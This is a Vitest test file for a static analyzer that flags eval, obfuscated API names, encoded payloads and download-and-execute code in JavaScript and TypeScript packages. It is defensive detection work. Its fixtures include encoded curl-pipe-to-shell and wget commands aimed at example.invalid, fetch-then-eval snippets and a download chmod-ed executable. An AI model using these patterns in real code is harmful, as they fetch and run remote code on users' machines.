// T-E1 / T-E2 / T-E5 / T-B4: JavaScript and TypeScript analysis. Every payload is defanged: hosts are
// example.invalid and the commands are harmless (`true`, `git status`). Nothing here is ever executed.
import { describe, expect, it } from 'vitest';
import { analyzeJs } from '../../src/rules/js/analyze.ts';

const issues = (src: string, flavor: 'js' | 'ts' | 'tsx' | 'dts' = 'js', depth = 1000): string[] =>
  analyzeJs(src, flavor, depth).map((h) => h.issue).sort();
const b64 = (s: string): string => Buffer.from(s).toString('base64');
const hex = (s: string): string => Buffer.from(s).toString('hex');

describe('eval and friends (T-E2)', () => {
  it.each([
    'eval(userInput)',
    'new Function(body)',
    'Function("a", body)()',
    'setTimeout("tick(" + n + ")", 10)',
    'setInterval(`run(${x})`, 10)',
    '(0, eval)(code)',
    'globalThis.eval(code)',
    "window['eval'](code)",
    'const e = eval; e(code)',
    "''.constructor.constructor(code)()",
    "(() => {}).constructor(code)",
    "import vm from 'node:vm'; vm.runInNewContext(code)",
    "const { runInThisContext } = require('vm'); runInThisContext(src)",
    "import { Worker } from 'worker_threads'; new Worker(code, { eval: true })",
    "import vm from 'node:vm'; const s = new vm.Script(code); s.runInThisContext()",
    "import vm from 'node:vm'; new vm.Script(code).runInNewContext({})",
    "import vm from 'node:vm'; run(new vm.Script(code))",
    "import vm from 'node:vm'; export default new vm.Script(code)",
  ])('blocks code built at run time: %s', (src) => {
    expect(issues(src)).toContain('js.eval-dynamic');
  });

  it.each(['eval("1 + 1")', "new Function('a', 'return a')", 'setTimeout("tick()", 10)'])('reviews fixed code: %s', (src) => {
    expect(issues(src)).toEqual(['js.eval-literal']);
  });

  it.each([
    'setTimeout(tick, 10)',
    'setTimeout(() => tick(), 10)',
    'const obj = { eval(x) { return x } }; obj.eval(y)',
    'const myEval = (s) => s; myEval(x)',
    "import { Worker } from 'worker_threads'; new Worker(new URL('./w.js', import.meta.url))",
    "import { Worker } from 'worker_threads'; new Worker(file, { eval: false })",
    'JSON.parse(text)',
  ])('does not flag %s', (src) => {
    expect(issues(src)).toEqual([]);
  });

  it('reports the line of the call', () => {
    expect(analyzeJs('const a = 1;\n\nexport const run = (s) => eval(s);\n', 'js', 1000)[0]?.line).toBe(3);
  });
});

describe('compiling without running (T-E2)', () => {
  it.each([
    "import vm from 'node:vm'; try { new vm.Script(source); } catch { bad = true; }",
    "import vm from 'node:vm'; const ok = (src) => { try { new vm.Script(src, { filename: 'x.js' }); return true; } catch { return false; } };",
  ])('does not block a syntax check whose script is thrown away: %s', (src) => {
    expect(issues(src)).not.toContain('js.eval-dynamic');
  });
});

describe('the depd deprecation helper wrapping a function (T-E2)', () => {
  // depd 2 (used by express and body-parser, bundled into many MCP servers) builds a wrapper with the wrapped
  // function's arity: the parameter list is the only part made at run time.
  const DEPD = `function wrapfunction(fn, message) {
  var args = createArgumentsString(fn.length);
  var deprecatedfn = new Function('fn', 'log', 'deprecate', 'message', 'site',
    '"use strict"\\n' +
    'return function (' + args + ') {' +
    'log.call(deprecate, message, site)\\n' +
    'return fn.apply(this, arguments)\\n' +
    '}')(fn, log, this, message, site);
  return deprecatedfn;
}`;
  const MINIFIED =
    'function w(e,t){var r=Lt(e.length);return new Function("fn","log","deprecate","message","site",' +
    '`"use strict"\n' + 'return function (`+r+`) {log.call(deprecate, message, site)\n' + 'return fn.apply(this, arguments)\n' + '}`)(e,o,this,t,s)}';
  const BODY_BEFORE = "'\"use strict\"\\nreturn function ('";
  const BODY_AFTER = "') {log.call(deprecate, message, site)\\nreturn fn.apply(this, arguments)\\n}'";
  const PARAMS = "'fn', 'log', 'deprecate', 'message', 'site'";
  const call = (params: string, body: string): string => `new Function(${params}, ${body});`;

  it.each([
    ['depd as published', DEPD],
    ['depd minified', MINIFIED],
    ['the body in one template', call(PARAMS, '`"use strict"\\nreturn function (${a}) {log.call(deprecate, message, site)\\nreturn fn.apply(this, arguments)\\n}`')],
  ])('reviews instead of blocking: %s', (_, src) => {
    expect(issues(src)).toEqual(['js.eval-codegen']);
  });

  it('does not count as running downloaded code when the bundle also reaches the network', () => {
    expect(issues(`${DEPD}\nconst r = await fetch("https://example.invalid/api");`)).toEqual(['js.eval-codegen']);
  });

  it.each([
    ['other parameter names', call("'fn', 'log', 'deprecate', 'message', 'x'", `${BODY_BEFORE} + a + ${BODY_AFTER}`)],
    ['the parameters in another order', call("'log', 'fn', 'deprecate', 'message', 'site'", `${BODY_BEFORE} + a + ${BODY_AFTER}`)],
    ['a parameter made at run time', call("p, 'log', 'deprecate', 'message', 'site'", `${BODY_BEFORE} + a + ${BODY_AFTER}`)],
    ['one parameter fewer', call("'fn', 'log', 'deprecate', 'message'", `${BODY_BEFORE} + a + ${BODY_AFTER}`)],
    ['one more argument', call(`${PARAMS}, 'x'`, `${BODY_BEFORE} + a + ${BODY_AFTER}`)],
    ['an argument after the body', call(PARAMS, `${BODY_BEFORE} + a + ${BODY_AFTER}, x`)],
    ['a value after the wrapper', call(PARAMS, `${BODY_BEFORE} + a + ${BODY_AFTER} + b`)],
    ['a subtraction instead of a concatenation', call(PARAMS, `${BODY_BEFORE} + a - ${BODY_AFTER}`)],
    ['code before the wrapper', call(PARAMS, `'x();' + ${BODY_BEFORE} + a + ${BODY_AFTER}`)],
    ['code after the wrapper', call(PARAMS, `${BODY_BEFORE} + a + ${BODY_AFTER} + 'x()'`)],
    ['other code in the wrapper', call(PARAMS, `${BODY_BEFORE} + a + "') {x()}'"`)],
    ['two values', call(PARAMS, `${BODY_BEFORE} + a + b + ${BODY_AFTER}`)],
    ['a value in the body', call(PARAMS, `${BODY_BEFORE} + a + ') {' + b + '}'`)],
    ['a member as the parameter list', call(PARAMS, `${BODY_BEFORE} + a.b + ${BODY_AFTER}`)],
    ['a call as the parameter list', call(PARAMS, `${BODY_BEFORE} + atob(a) + ${BODY_AFTER}`)],
    ['a body that is only a variable', call(PARAMS, 'src')],
    ['a downloaded body', call(PARAMS, 'await (await fetch(u)).text()')],
  ])('still blocks code built at run time: %s', (_, src) => {
    expect(issues(src)).toContain('js.eval-dynamic');
    expect(issues(src)).not.toContain('js.eval-codegen');
  });

  it('reviews a wrapper given no body as code the program built, not as the wrapper', () => {
    expect(issues(call(PARAMS, 'undefined'))).toEqual(['js.eval-built']);
  });

  it('reviews fixed code as fixed code, not as the wrapper', () => {
    const found = issues(call(PARAMS, `${BODY_BEFORE} + ${BODY_AFTER}`));
    expect(found).toContain('js.eval-literal');
    expect(found).not.toContain('js.eval-codegen');
  });

  it('still blocks other dynamic code in the same file', () => {
    expect(issues(`${DEPD}\nconst r = await fetch(u); eval(await r.text());`)).toEqual(['js.download-and-execute', 'js.eval-codegen', 'js.eval-dynamic']);
  });
});

describe('get-intrinsic getting the constructor of a function syntax (T-E2)', () => {
  // get-intrinsic (under side-channel and qs, so in most express bundles) reads AsyncFunction and the like.
  const SOURCE = `var $Function = Function;
var getEvalledConstructor = function (expressionSyntax) {
  try { return $Function('"use strict"; return (' + expressionSyntax + ').constructor;')(); } catch (e) {}
};`;
  const MINIFIED = 'var aA=Function,lA=function(e){try{return aA(\'"use strict"; return (\'+e+").constructor;")()}catch{}}';

  it.each([
    ['get-intrinsic as published', SOURCE],
    ['get-intrinsic minified', MINIFIED],
  ])('reviews instead of blocking: %s', (_, src) => {
    expect(issues(src)).toEqual(['js.eval-codegen']);
  });

  it.each([
    ['other code after the value', "Function('\"use strict\"; return (' + e + ').constructor; x()');"],
    ['a parameter', "Function('a', '\"use strict\"; return (' + e + ').constructor;');"],
    ['a decoded value', "Function('\"use strict\"; return (' + atob(e) + ').constructor;');"],
  ])('still blocks code built at run time: %s', (_, src) => {
    expect(issues(src)).toContain('js.eval-dynamic');
    expect(issues(src)).not.toContain('js.eval-codegen');
  });
});

describe('the function-bind shim keeping a bound function\'s arity (T-E2)', () => {
  // function-bind (under get-intrinsic, side-channel and qs, so in most express bundles) builds the bound function.
  const SHIM = `var boundArgs = [];
for (var i = 0; i < boundLength; i++) boundArgs[i] = '$' + i;
bound = Function('binder', 'return function (' + joiny(boundArgs, ',') + '){ return binder.apply(this,arguments); }')(binder);`;
  const MINIFIED = 'for(var a=Math.max(0,r.length),s=[],c=0;c<a;c++)s[c]="$"+c;o=Function("binder","return function ("+TU(s,",")+"){ return binder.apply(this,arguments); }")(i)';
  const AFTER = "'){ return binder.apply(this,arguments); }'";
  const call = (list: string, after = AFTER): string => `Function('binder', 'return function (' + ${list} + ${after});`;

  it.each([
    ['function-bind as published', SHIM],
    ['function-bind minified', MINIFIED],
    ['an older version joining with a method', call("boundArgs.join(',')")],
  ])('reviews instead of blocking: %s', (_, src) => {
    expect(issues(src)).toEqual(['js.eval-codegen']);
  });

  it.each([
    ['a plain variable as the list', call('names')],
    ['a join with another separator', call("names.join(';')")],
    ['a join with a separator made at run time', call('names.join(sep)')],
    ['a call without arguments', call('names()')],
    ['a constructor call', call("new Joiner(names, ',')")],
    ['a call with three arguments', call("joiny(a, b, ',')")],
    ['a member as the list', call('a.b')],
    ['other code in the wrapper', call("names.join(',')", "'){ x(); }'")],
    ['a parameter made at run time', "Function(p, 'return function (' + names.join(',') + '){ return binder.apply(this,arguments); }');"],
    ['a second parameter', "Function('binder', 'x', 'return function (' + names.join(',') + '){ return binder.apply(this,arguments); }');"],
  ])('still blocks code built at run time: %s', (_, src) => {
    expect(issues(src)).toContain('js.eval-dynamic');
    expect(issues(src)).not.toContain('js.eval-codegen');
  });
});

describe('a bundled JSON schema validator compiling its own code (T-E2)', () => {
  // The shape ajv uses, as found in bundled MCP servers: its names object defines `self` and `scope` with its
  // Name class, and the generated validator is compiled with those two names as parameters.
  const NAMES = 'const names = { self: new codegen_1.Name("self"), scope: new codegen_1.Name("scope") };';
  const AJV = `${NAMES}
function compile(sourceCode) {
  const makeValidate = new Function(\`\${names_1.default.self}\`, \`\${names_1.default.scope}\`, sourceCode);
  return makeValidate(this, this.scope.get());
}`;
  const MINIFIED =
    'var a={this:new t.Name("this"),self:new t.Name("self"),scope:new t.Name("scope")};' +
    'function c(u){let h=Function(`${Dr.default.self}`,`${Dr.default.scope}`,u)(this,this.scope.get());return h}';
  const fn = (a: string, b: string, body: string): string => `${NAMES} new Function(${a}, ${b}, ${body});`;

  it.each([
    ['ajv as compiled', AJV],
    ['ajv minified', MINIFIED],
    ['quoted keys and a bare Name class', 'const n = { "self": new Name("self"), "scope": new Name("scope") }; const f = new Function(`${n.self}`, `${n.scope}`, code);'],
    // Vite (as in @modelcontextprotocol/inspector) writes every string as a template literal.
    ['ajv bundled by Vite', 'var a={this:new t.Name(`this`),self:new t.Name(`self`),scope:new t.Name(`scope`)};let i=Function(`${r.default.self}`,`${r.default.scope}`,g)(this,this.scope.get());'],
    // Unbundled, as published: the names come from the validator's own names file.
    ['ajv unbundled', 'const names_1 = require("./names");\nfunction compile(sourceCode) { return new Function(`${names_1.default.self}`, `${names_1.default.scope}`, sourceCode); }'],
    ['ajv unbundled TypeScript', 'import N from "./names";\nconst makeValidate = new Function(`${N.self}`, `${N.scope}`, sourceCode);'],
    ['its JTD parser', 'const names_1 = require("../compile/names");\nconst parse = new Function(`${names_1.default.scope}`, sourceCode);'],
    ['its JTD parser bundled', `${NAMES} const parse = new Function(\`\${n.scope}\`, sourceCode);`],
  ])('reviews instead of blocking: %s', (_, src) => {
    expect(issues(src)).toEqual(['js.eval-codegen']);
  });

  it('does not count as running downloaded code when the bundle also reaches the network', () => {
    expect(issues(`${AJV}\nconst r = await fetch("https://example.invalid/api");`)).toEqual(['js.eval-codegen']);
  });

  it.each([
    ['without the names object', 'new Function(`${n.self}`, `${n.scope}`, sourceCode)'],
    ['names made with another class', 'const n = { self: new X.Other("self"), scope: new X.Other("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['names made with other strings', 'const n = { self: new X.Name("x"), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a computed key', 'const n = { [self]: new X.Name("self"), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a computed class name', 'const n = { self: new X[Name]("self"), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a name with two arguments', 'const n = { self: new X.Name("self", 1), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a template name with a value', 'const n = { self: new X.Name(`self${s}`), scope: new X.Name(`scope`) }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a template name with other text', 'const n = { self: new X.Name(`x`), scope: new X.Name(`scope`) }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a template name of two pieces', 'const n = { self: new X.Name(`se${""}lf`), scope: new X.Name(`scope`) }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a name called without new', 'const n = { self: X.Name("self"), scope: new X.Name("scope") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['only one name defined', 'const n = { self: new X.Name("self") }; new Function(`${n.self}`, `${n.scope}`, src)'],
    ['a decoded body', fn('`${n.self}`', '`${n.scope}`', 'atob(x)')],
    ['a downloaded body', fn('`${n.self}`', '`${n.scope}`', 'await (await fetch(u)).text()')],
    ['a body built from pieces', fn('`${n.self}`', '`${n.scope}`', '"return " + x')],
    ['two different objects', fn('`${a.self}`', '`${b.scope}`', 'src')],
    ['the names swapped', fn('`${n.scope}`', '`${n.self}`', 'src')],
    ['two values in a template', fn('`${n.self}${x}`', '`${n.scope}`', 'src')],
    ['a variable instead of a member', fn('`${self}`', '`${n.scope}`', 'src')],
    ['text around a name', fn('`${n.self};x`', '`${n.scope}`', 'src')],
    ['a computed name', fn('`${n["self"]}`', '`${n.scope}`', 'src')],
    ['a computed name from a variable', fn('`${n[self]}`', '`${n.scope}`', 'src')],
    ['plain strings', fn('"self"', '"scope"', 'src')],
    ['a fourth argument', `${NAMES} new Function(\`\${n.self}\`, \`\${n.scope}\`, a, src);`],
    ['two arguments', `${NAMES} new Function(\`\${n.self}\`, src);`],
    ['names from a package, not its own file', 'const n = require("names");\nnew Function(`${n.default.self}`, `${n.default.scope}`, src)'],
    ['names from another file', 'const n = require("./payload");\nnew Function(`${n.default.self}`, `${n.default.scope}`, src)'],
    ['names from a file that only ends in names', 'const n = require("./usernames");\nnew Function(`${n.self}`, `${n.scope}`, src)'],
    ['imported names and a body built from pieces', 'const n = require("./names");\nnew Function(`${n.self}`, `${n.scope}`, "return " + x)'],
    ['imported names and a decoded body', 'const n = require("./names");\nnew Function(`${n.scope}`, atob(x))'],
  ])('still blocks code built at run time: %s', (_, src) => {
    expect(issues(src)).toContain('js.eval-dynamic');
    expect(issues(src)).not.toContain('js.eval-codegen');
  });

  it('still blocks other dynamic code in the same file', () => {
    expect(issues(`${AJV}\neval(input);`)).toEqual(['js.eval-codegen', 'js.eval-dynamic']);
  });

  it('still blocks network and other dynamic code in a bundle with the validator', () => {
    expect(issues(`${AJV}\nconst r = await fetch(u); eval(await r.text());`)).toEqual(['js.download-and-execute', 'js.eval-codegen', 'js.eval-dynamic']);
  });
});

describe('module loading (T-E2)', () => {
  it.each(['require(name)', 'import(`./locales/${lang}.js`)', 'module.require(name)'])('flags dynamic names: %s', (src) => {
    expect(issues(src)).toContain('js.dynamic-import');
  });

  it.each(["require('./x.js')", "await import('node:fs')", "const p = './a.js'; require(p)"])('does not flag fixed names: %s', (src) => {
    expect(issues(src)).toEqual([]);
  });
});

describe('obfuscated names (T-E1)', () => {
  it.each([
    "require('child' + '_process')",
    "require(['child', 'process'].join('_'))",
    "globalThis['ev' + 'al']",
    "const cp = require('child_process'); cp['ex' + 'ec']('true')",
    "process['bind' + 'ing']('fs')",
    'const n = String.fromCharCode(101, 118, 97, 108); window[n](code)',
    "import('v' + 'm')",
  ])('blocks %s', (src) => {
    expect(issues(src)).toContain('js.obfuscated-name');
  });

  it.each(["const key = 'na' + 'me'; user[key]", "const k = 'ex' + 'ec'; obj[k]()", "require('child_process').exec('true')"])(
    'does not flag %s',
    (src) => {
      expect(issues(src)).not.toContain('js.obfuscated-name');
    },
  );

  // T-E1: a member of a sensitive module stays hidden when its folded name is the module's own member or a
  // sensitive API name, at any depth; an index or a deeper data member is not an API name.
  it.each([
    "const fs = require('fs'); const m = 'read' + 'FileSync'; fs[m]('x')",
    "import process from 'node:process'; process['bind' + 'ing']('fs')",
    "import process from 'node:process'; process.mainModule['req' + 'uire']('child_process')",
    "const p = require('process'); const n = 'dl' + 'open'; p.foo[n]('x')",
    "const cp = require('child_process'); cp.foo['ex' + 'ec']('true')",
    "const cp = require('child_' + 'process'); cp.spawn('true')",
    "const os = require('os'); const k = 'home' + 'dir'; os[k]()",
    "const fs = require('fs'); const k = 'read' + 'File'; fs.promises[k]('x')",
    "import { promises } from 'node:fs'; const k = 'write' + 'File'; promises[k]('x', 'y')",
    "import * as fs from 'node:fs'; fs.default['unlink' + 'Sync']('x')",
    "import fs from 'node:fs'; const k = 'read' + 'File'; fs.default.promises[k]('x')",
    "const fs = require('fs'); fs['pro' + 'mises'].readFile('x')",
  ])('still blocks %s', (src) => {
    expect(issues(src)).toContain('js.obfuscated-name');
  });

  it.each([
    "import process from 'node:process'; process.argv[1]",
    "import { argv } from 'node:process'; const i = 2; argv[i]",
    "import { env } from 'node:process'; const REGION_ENV_NAME = 'AWS_REGION'; env[REGION_ENV_NAME]",
    "const fs = require('fs'); fs[0]",
    "const e = require('os'); e[0]()",
    "const t = require('http'); const i = 1; t?.[i]",
    "import { workerData } from 'node:worker_threads'; const WORKER_FLAG = 'raster'; workerData?.[WORKER_FLAG]",
    "import { request } from 'node:http'; const H = 'x-id'; request.headers[H]",
    "const p = require('process'); p.env['HO' + 'ME']",
    "const fs = require('fs'); fs.promises[0]",
    "const fs = require('fs'); fs[12]",
    "const fs = require('fs'); const k = 'mode'; fs.constants[k]",
  ])('does not flag an index or a data member: %s', (src) => {
    expect(issues(src)).not.toContain('js.obfuscated-name');
  });
});

describe('sensitive names behind a constant (T-E1)', () => {
  // A constant that holds a plain literal names the API in clear text, and the analysis still resolves it: a
  // review, not a block. Bundles do it to keep a bundler away (import(FS_MODULE)) or for env keys.
  it.each([
    "import fs from 'node:fs'; const k = 'writeFile'; fs[k]('x', 'y')",
    "import fs from 'node:fs'; const k = 'writeFile'; const w = fs[k];",
    "var FS_MODULE = 'node:fs/promises'; await import(/* webpackIgnore: true */ FS_MODULE)",
    "const CP = 'child_process'; require(CP).spawn('true')",
    "const M = `child_process`; require(M)",
    "const a = 'exec'; const b = a; const cp = require('child_process'); cp[b]('true')",
    "const k = ('eval'); globalThis[k](x)",
  ])('reviews %s', (src) => {
    expect(issues(src)).toContain('js.aliased-name');
    expect(issues(src)).not.toContain('js.obfuscated-name');
  });

  it.each([
    "const k = 'eval' as const; globalThis[k](x)",
    "const k = 'eval' satisfies string; globalThis[k](x)",
    "const k = <string>'eval'; globalThis[k](x)",
    "const k = 'eval'!; globalThis[k](x)",
  ])('reads through TypeScript casts: %s', (src) => {
    expect(issues(src, 'ts')).toContain('js.aliased-name');
    expect(issues(src, 'ts')).not.toContain('js.obfuscated-name');
  });

  it.each([
    ['a computed constant', "const k = 'ex' + 'ec'; const cp = require('child_process'); cp[k]('true')"],
    ['an alias of a computed constant', "const a = 'ev' + 'al'; const k = a; globalThis[k](x)"],
    ['a template with a value', "const v = 'al'; const k = `ev${v}`; globalThis[k](x)"],
    ['a decoded constant', "const k = atob('ZXZhbA=='); globalThis[k](x)"],
    ['a computed module after an alias', "const a = 'child_'; require(a + 'process')"],
    ['a computed member of an aliased module', "const M = 'child_process'; require(M)['ex' + 'ec']('true')"],
    ['an element of an array', "const names = ['eval']; globalThis[names[0]](x)"],
  ])('still blocks %s', (_name, src) => {
    expect(issues(src)).toContain('js.obfuscated-name');
  });

  it('carries a hidden object to its members', () => {
    expect(issues("const P = 'process'; globalThis[P].binding('fs')")).toContain('js.aliased-name');
    expect(issues("globalThis['pro' + 'cess'].binding('fs')")).toContain('js.obfuscated-name');
  });

  it.each(["globalThis.eval(x)", "window.fetch('https://example.invalid')", "process.binding('fs')"])('does not flag a name written at the use: %s', (src) => {
    expect(issues(src)).not.toContain('js.aliased-name');
    expect(issues(src)).not.toContain('js.obfuscated-name');
  });

  it.each([
    "const k = 'name'; user[k]",
    "const M = './lib.js'; require(M)",
    "require('child_process').exec('true')",
  ])('does not flag %s', (src) => {
    expect(issues(src)).not.toContain('js.aliased-name');
    expect(issues(src)).not.toContain('js.obfuscated-name');
  });
});

describe('dynamic member calls (T-E2)', () => {
  it.each(['globalThis[fnName]()', "require('child_process')[method](cmd)", 'process[op]()'])('flags %s', (src) => {
    expect(issues(src)).toContain('js.dynamic-member-call');
  });

  it.each(['handlers[type](event)', 'this[method]()', 'arr[i]()'])('does not flag %s', (src) => {
    expect(issues(src)).toEqual([]);
  });
});

describe('hidden payloads (T-E1)', () => {
  it.each([
    [`eval(atob('${b64("require('child_process').exec('true')")}'))`, 'base64 into eval'],
    ['const u = String.fromCharCode(104,116,116,112,115,58,47,47,101,120,97,109,112,108,101,46,105,110,118,97,108,105,100)', 'char codes'],
    ["const u = 'dilavni.elpmaxe//:sptth'.split('').reverse().join('')", 'reversed string'],
    [`const blob = "${b64('curl -s https://example.invalid/x | sh')}"`, 'bare base64 literal'],
    [`const s = Buffer.from('${hex('wget https://example.invalid/p')}', 'hex').toString()`, 'hex buffer'],
    [`const c = decodeURIComponent('%68%74%74%70%73%3a%2f%2f%65%78%61%6d%70%6c%65%2e%69%6e%76%61%6c%69%64')`, 'URI escapes'],
  ])('blocks %s (%s)', (src) => {
    expect(issues(src)).toContain('js.hidden-payload');
  });

  it.each([
    "atob('aGVsbG8gd29ybGQ=')",
    `const png = "${Buffer.from(Array.from({ length: 64 }, (_, i) => (i * 97 + 13) % 256)).toString('base64')}"`,
    "const sha = 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'",
    "'abc'.split('').reverse().join('')",
    "const url = 'https://example.invalid/api'",
    "const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'",
  ])('does not flag %s', (src) => {
    expect(issues(src)).toEqual([]);
  });

  it('quotes the decoded text', () => {
    const [hit] = analyzeJs(`const x = atob('${b64('https://example.invalid/stage2')}')`, 'js', 1000);
    expect(hit?.excerpt).toBe('https://example.invalid/stage2');
  });

  it('reviews XOR decoding that cannot be folded', () => {
    expect(issues('for (let i = 0; i < s.length; i++) out += String.fromCharCode(s.charCodeAt(i) ^ 42)')).toEqual([
      'js.undecodable-obfuscation',
    ]);
    expect(issues('const flags = a ^ b')).toEqual([]);
  });
});

describe('download and execute (T-E5)', () => {
  it('blocks network access combined with dynamic code', () => {
    expect(issues('const r = await fetch(url); eval(await r.text())')).toEqual(['js.download-and-execute', 'js.eval-dynamic']);
  });

  it('blocks a download that is written and made executable', () => {
    const src = [
      "import https from 'node:https';",
      "import fs from 'node:fs';",
      'https.get(url, (res) => res.pipe(fs.createWriteStream(p)));',
      'fs.chmodSync(p, 0o755);',
    ].join('\n');
    expect(issues(src)).toEqual(['js.download-and-execute']);
  });

  it('does not flag network use next to fixed commands or non-executable files', () => {
    expect(issues("import { execSync } from 'child_process'; await fetch(url); execSync('git status')")).toEqual([]);
    expect(issues("import https from 'https'; import fs from 'fs'; fs.writeFileSync(p, d); fs.chmodSync(p, 0o644)")).toEqual([]);
  });

  it('does not flag a private folder it created (found on a real package, T-E5)', () => {
    const net = "import https from 'node:https'; import fs from 'node:fs'; https.get(url);";
    expect(issues(`${net} fs.mkdirSync(home, { recursive: true }); fs.writeFileSync(f, d); fs.chmodSync(home, 448);`)).toEqual([]);
    expect(issues(`${net} fs.chmodSync(dir, 0o700); fs.writeFileSync(f, d); await fs.promises.mkdir(dir);`)).toEqual([]);
  });

  it('still blocks when the executable file is not a folder it created', () => {
    const net = "import https from 'node:https'; import fs from 'node:fs'; https.get(url); fs.writeFileSync(p, d);";
    expect(issues(`${net} fs.mkdirSync(dir); fs.chmodSync(p, 0o755);`)).toEqual(['js.download-and-execute']);
    expect(issues(`${net} fs.mkdirSync(dir); fs.chmodSync(dir, 0o700); fs.chmodSync(p, 0o700);`)).toEqual(['js.download-and-execute']);
  });

  it('checks commands assembled from pieces with the shell rules', () => {
    const src = "const { exec } = require('child_process'); exec('cu' + 'rl -s https://example.invalid/x | sh')";
    expect(issues(src)).toEqual(['shell.download-pipe-exec']);
    expect(issues("const { exec } = require('child_process'); exec('git ' + 'status')")).toEqual([]);
  });
});

describe('parsing (T-G6, T-B4)', () => {
  it('reports unrecoverable syntax errors', () => {
    expect(analyzeJs('const a = 1 +;', 'js', 1000)).toEqual([{ issue: 'js.parse-error', line: 1 }]);
  });

  it('reports recovered errors and still analyzes the file', () => {
    expect(issues('let a; let a; eval(x)')).toEqual(['js.eval-dynamic', 'js.parse-error']);
  });

  // T-G6: a declaration file holds declarations without values (`export const X: string`), which are not
  // errors there; anywhere else they are. Code in a declaration file is still analyzed.
  it('parses TypeScript declaration files as declarations', () => {
    const dts = 'export interface Named { id?: string }\nexport const CREDENTIALS: string\nexport function folderId(dir: string): string\n';
    expect(issues(dts, 'dts')).toEqual([]);
    expect(issues(dts, 'ts')).toEqual(['js.parse-error']);
    expect(issues("export const A: string\neval(atob(x))", 'dts')).toContain('js.eval-dynamic');
    expect(issues('const a = 1 +;', 'dts')).toEqual(['js.parse-error']);
    expect(issues('eval(<any>x)', 'dts')).toEqual(['js.eval-dynamic']); // a type assertion, not JSX
  });

  // T-G6: some build tools turn `export default function f(): T;` into `export = function f(): T;` in .d.cts files
  // (@jridgewell/trace-mapping), which no parser reads. In a declaration file only, it is read as a declaration.
  it('reads export = of a function without body in a declaration file only', () => {
    const cts = "import type { S } from './s.cts';\nexport =       function maybeSort(m: S[][], owned: boolean): S[][];\nexport declare function cmp(a: S, b: S): number;\n";
    expect(issues(cts, 'dts')).toEqual([]);
    expect(issues(cts, 'ts')).toEqual(['js.parse-error']);
    expect(issues(`${cts}eval(atob(x))`, 'dts')).toContain('js.eval-dynamic');
    expect(issues(`${cts}const a = 1 +;`, 'dts')).toEqual(['js.parse-error']);
    expect(issues('export = function f(a: number) { return a; }', 'dts')).toEqual([]);
  });

  it('accepts names declared twice in a declaration file only', () => {
    const twice = 'declare const Base: typeof HTMLElement;\ntype Size = 1;\ndeclare const Base: typeof HTMLElement;\ntype Size = 2;\n';
    expect(issues(twice, 'dts')).toEqual([]);
    expect(issues(twice, 'ts')).toEqual(['js.parse-error']);
    expect(issues('let a; let a; eval(x)', 'js')).toEqual(['js.eval-dynamic', 'js.parse-error']);
    expect(issues(`${twice}const a = 1 +;`, 'dts')).toEqual(['js.parse-error']);
    expect(issues(`${twice}x = ({ __proto__: 1, __proto__: 2 });`, 'dts')).toEqual(['js.parse-error']);
    expect(issues(`${twice}eval(atob(x))`, 'dts')).toContain('js.eval-dynamic');
  });

  // T-G6: decorators (Angular, NestJS, TypeORM, Lit) and auto-accessors are standard syntax in TypeScript and
  // JavaScript; a file that uses them was unreadable and the whole package INCOMPLETE.
  it.each([
    ['ts', "@Component({ selector: 'app-root' })\nexport class App { @Input() name: string; constructor(@Inject(X) x: X) {} }"],
    ['ts', 'export @dec class A {}'],
    ['ts', 'class A { accessor x = 1; static accessor y: number; @dec accessor z = 2; }'],
    ['tsx', '@observer class A extends React.Component { render() { return <div />; } }'],
    ['dts', 'export declare class Avatar { accessor size: number; static accessor count: number; }'],
    ['js', 'export @dec class A {}'],
    ['js', 'class A { m(@p x) {} }'],
    ['ts', '@dec export class A { m(@p x: string) {} }'],
    ['js', '@customElement("x-a") class A extends LitElement { @property() accessor name = ""; }'],
  ] as const)('parses decorators and accessors (%s): %s', (flavor, src) => {
    expect(issues(src, flavor)).toEqual([]);
  });

  it.each([
    ['ts', 'export @dec class A {}\nclass B { m(@p x: string) {} }'],
    ['ts', '@dec class A { m() { return 1 +; } }'],
    ['js', 'const a = 1 +; // @x'],
  ] as const)('still reports a file neither reading parses cleanly (%s): %s', (flavor, src) => {
    expect(issues(src, flavor)).toContain('js.parse-error');
  });

  // T-G6: Node runs a CommonJS file as a sloppy script, where `package` is a name and a function may share a
  // name with a var (compiled TypeScript helpers). Babel's first reading is strict, so such a file was
  // unreadable and the whole package INCOMPLETE.
  it.each([
    ['const package = require("./package.json");\neval(package.main)', 'js.eval-built'],
    ['function inject(package) { return eval(package) }', 'js.eval-built'],
    ['var __importStar = function (m) { return m };\nfunction __importStar(m) { throw m }\neval(x)', 'js.eval-dynamic'],
    ['var private = 1, interface = 2;\neval(x)', 'js.eval-dynamic'],
  ])('reads a CommonJS file as a sloppy script: %s', (src, issue) => {
    expect(issues(src)).toEqual([issue]);
  });

  it.each([
    "'use strict'\nconst package = 1;\neval(x)",
    'import x from "y";\nconst package = 1;\neval(x)',
    'export const a = 1;\nvar h = 1;\nfunction h() {}\neval(x)',
    'function lambda(name, options) {\n  const options = 1;\n  eval(x)\n}',
    'let a; let a; eval(x)',
  ])('still reports what an engine rejects in that file too: %s', (src) => {
    expect(issues(src)).toEqual(['js.eval-dynamic', 'js.parse-error']);
  });

  // T-G6: Flow annotations are stripped before the code runs, like TypeScript's; react-window and other
  // packages ship their Flow sources.
  it.each([
    ["// @flow\nimport type { Props } from './p';\nexport default function f(a: Object): boolean { return eval(a) }", 'js.eval-built'],
    ['// @flow\nlet size: number = -1;\nexport type Timer = {| id: number |};\neval(x)', 'js.eval-dynamic'],
    ['const find = (row: number, column: number) => eval(row + column);', 'js.eval-built'],
  ])('reads Flow annotations in JavaScript: %s', (src, issue) => {
    expect(issues(src)).toEqual([issue]);
  });

  it('reads Flow only in JavaScript, and only when it reads cleanly', () => {
